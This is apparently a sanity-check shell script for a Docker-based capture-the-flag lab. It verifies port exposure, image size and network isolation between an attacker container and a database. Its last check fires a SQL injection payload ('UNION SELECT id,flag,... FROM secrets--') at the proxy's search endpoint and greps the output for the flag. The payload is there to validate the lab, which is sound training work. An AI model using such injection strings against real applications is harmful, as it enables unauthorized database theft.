#!/bin/sh
# Host-side sanity checks. Run from the repo root after: docker compose up -d --build
set -u
pass() { echo "[PASS] $1"; }
fail() { echo "[FAIL] $1"; }

echo "== Containers =="
docker compose ps

echo; echo "== Published ports (expect ONLY 127.0.0.1:2222->22) =="
docker compose ps --format '{{.Name}} {{.Ports}}'

echo; echo "== Attacker image size (must be < 300 MB) =="
docker images --format '{{.Repository}}:{{.Tag}}  {{.Size}}' | grep -i attacker

echo; echo "== Isolation: attacker must NOT reach db =="
if docker compose exec -T attacker ping -c 1 -W 2 db >/dev/null 2>&1; then
  fail "attacker can reach db (segmentation broken)"
else
  pass "attacker cannot reach db"
fi

echo; echo "== Attacker reaches proxy =="
if docker compose exec -T attacker curl -s -o /dev/null -w '%{http_code}' http://proxy | grep -q 200; then
  pass "http://proxy answers 200"
else
  fail "http://proxy unreachable"
fi

echo; echo "== Exploit =="
docker compose exec -T attacker curl -s -G "http://proxy/search" \
  --data-urlencode "q=' UNION SELECT id,flag,'x' FROM secrets--" | grep -o 'CODE213{[^}]*}' \
  && pass "flag captured" || fail "flag not found"
